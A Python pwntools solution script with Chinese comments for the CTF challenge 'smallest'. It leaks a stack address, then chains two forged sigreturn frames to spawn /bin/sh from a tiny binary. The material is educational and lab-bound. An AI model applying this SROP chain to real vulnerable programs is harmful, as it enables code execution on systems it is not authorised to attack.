#!/usr/bin/env python3
"""SROP —— 2016 年 360 春秋杯 "smallest"（ctf-wiki 高级 ROP/SROP 的示例题）。

题目只有一个 408 字节的 64 位 ELF，全部代码就是：

    4000b0: xor rax, rax        ; rax = 0 → read
    4000b3: mov edx, 0x400
    4000b8: mov rsi, rsp        ; 写到当前栈顶
    4000bb: mov rdi, rax        ; fd = 0
    4000be: syscall
    4000c0: ret

没有 libc、没有 "/bin/sh"、没有 pop 系列 gadget，唯一能用的“原语”是
read(0, rsp, 0x400) + ret。能做的只有两件事：

  1. 用 read 往栈上写数据，再用 ret 把返回地址换成 0x4000b3/0x4000b0；
  2. 让 rax = 15 之后执行 syscall，触发 rt_sigreturn —— 内核会把栈上
     248 字节的 sigcontext 一次性装进所有寄存器，等于“任意寄存器赋值”。

于是攻击分三段：先泄漏栈地址，再用 SIGRETURN 完成一次 read 并拿到栈上
控制权，最后用第二个 sigcontext 把 rax/rdi/rsi/rdx/rip 设成 execve("/bin/sh")。
"""
import platform
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from pwn import (SigreturnFrame, constants, context, flat, log, p64, sleep,
                 u64)

from common import load, launch, prove

BIN = "challenges/srop/smallest/smallest"


def launcher() -> list[str]:
    """原生 x86_64 直接跑；aarch64 宿主机上用 qemu-x86_64（Rosetta 不支持 rt_sigreturn）。"""
    target = str(Path(__file__).resolve().parents[1] / BIN)
    if platform.machine() in ("x86_64", "amd64"):
        return [target]
    return ["qemu-x86_64", target]


SH_OFF = 0x200          # "/bin/sh" 放在 frame 之后，避免被 304 字节的 sigcontext 覆盖
START = 0x4000B0        # xor rax,rax; mov edx,0x400; ...; syscall; ret
SYSCALL_RET = 0x4000BE  # 只执行 syscall; ret


def leak_stack(sh) -> int:
    """第 1 段：把 read 的返回地址改成 0x4000b3，让 rax=1，走 write 泄漏栈。"""
    sh.send(p64(START) * 3)          # 读进来的 24 字节，ret 又回到 start
    sleep(0.3)                       # 每次 read 只该拿到一次 send 的内容，必须错开
    sh.send(b"\xb3")                 # 只改返回地址最低字节：0x4000b0 → 0x4000b3
    leak = sh.recv(timeout=3)
    log.info("泄漏到的前 32 字节：%s", leak[:32].hex())
    return u64(leak[8:16])


def main() -> int:
    context.arch = "amd64"
    elf = load(BIN)
    log.info("代码段只有 %d 字节：ok", elf.get_section_by_name(".text")["sh_size"])

    sh = launch(BIN, argv=launcher())
    stack_addr = leak_stack(sh)
    log.success("栈地址 = %#x", stack_addr)

    # 第 2 段：第一个 sigcontext —— read(0, stack_addr, 0x400)，执行完回到 syscall;ret
    frame = SigreturnFrame()
    frame.rax = constants.SYS_read
    frame.rdi = 0
    frame.rsi = stack_addr
    frame.rdx = 0x400
    frame.rsp = stack_addr
    frame.rip = SYSCALL_RET
    sh.send(p64(START) + b"a" * 8 + bytes(frame))
    sleep(0.3)
    log.info("已投递第一个 sigcontext：read(0, %#x, 0x400)", stack_addr)

    # rax = 15（这次 read 的返回值）→ rt_sigreturn
    sh.send(p64(SYSCALL_RET) + b"b" * 7)
    sleep(0.3)
    log.info("触发 rt_sigreturn：内核按栈上的 sigcontext 装载寄存器")

    # 第 3 段：第二个 sigcontext —— execve("/bin/sh", 0, 0)
    frame2 = SigreturnFrame()
    frame2.rax = constants.SYS_execve
    frame2.rdi = stack_addr + SH_OFF      # "/bin/sh" 落在 frame 之后
    frame2.rsi = 0
    frame2.rdx = 0
    frame2.rsp = stack_addr
    frame2.rip = SYSCALL_RET

    payload = p64(START) + b"b" * 8 + bytes(frame2)
    payload = payload.ljust(SH_OFF, b"\x00") + b"/bin/sh\x00"
    sh.send(payload)
    sleep(0.3)
    sh.send(p64(SYSCALL_RET) + b"b" * 7)
    log.info("第二个 sigcontext：execve(\"/bin/sh\", NULL, NULL)")

    sleep(0.3)
    return 0 if prove(sh) else 1


if __name__ == "__main__":
    raise SystemExit(main())
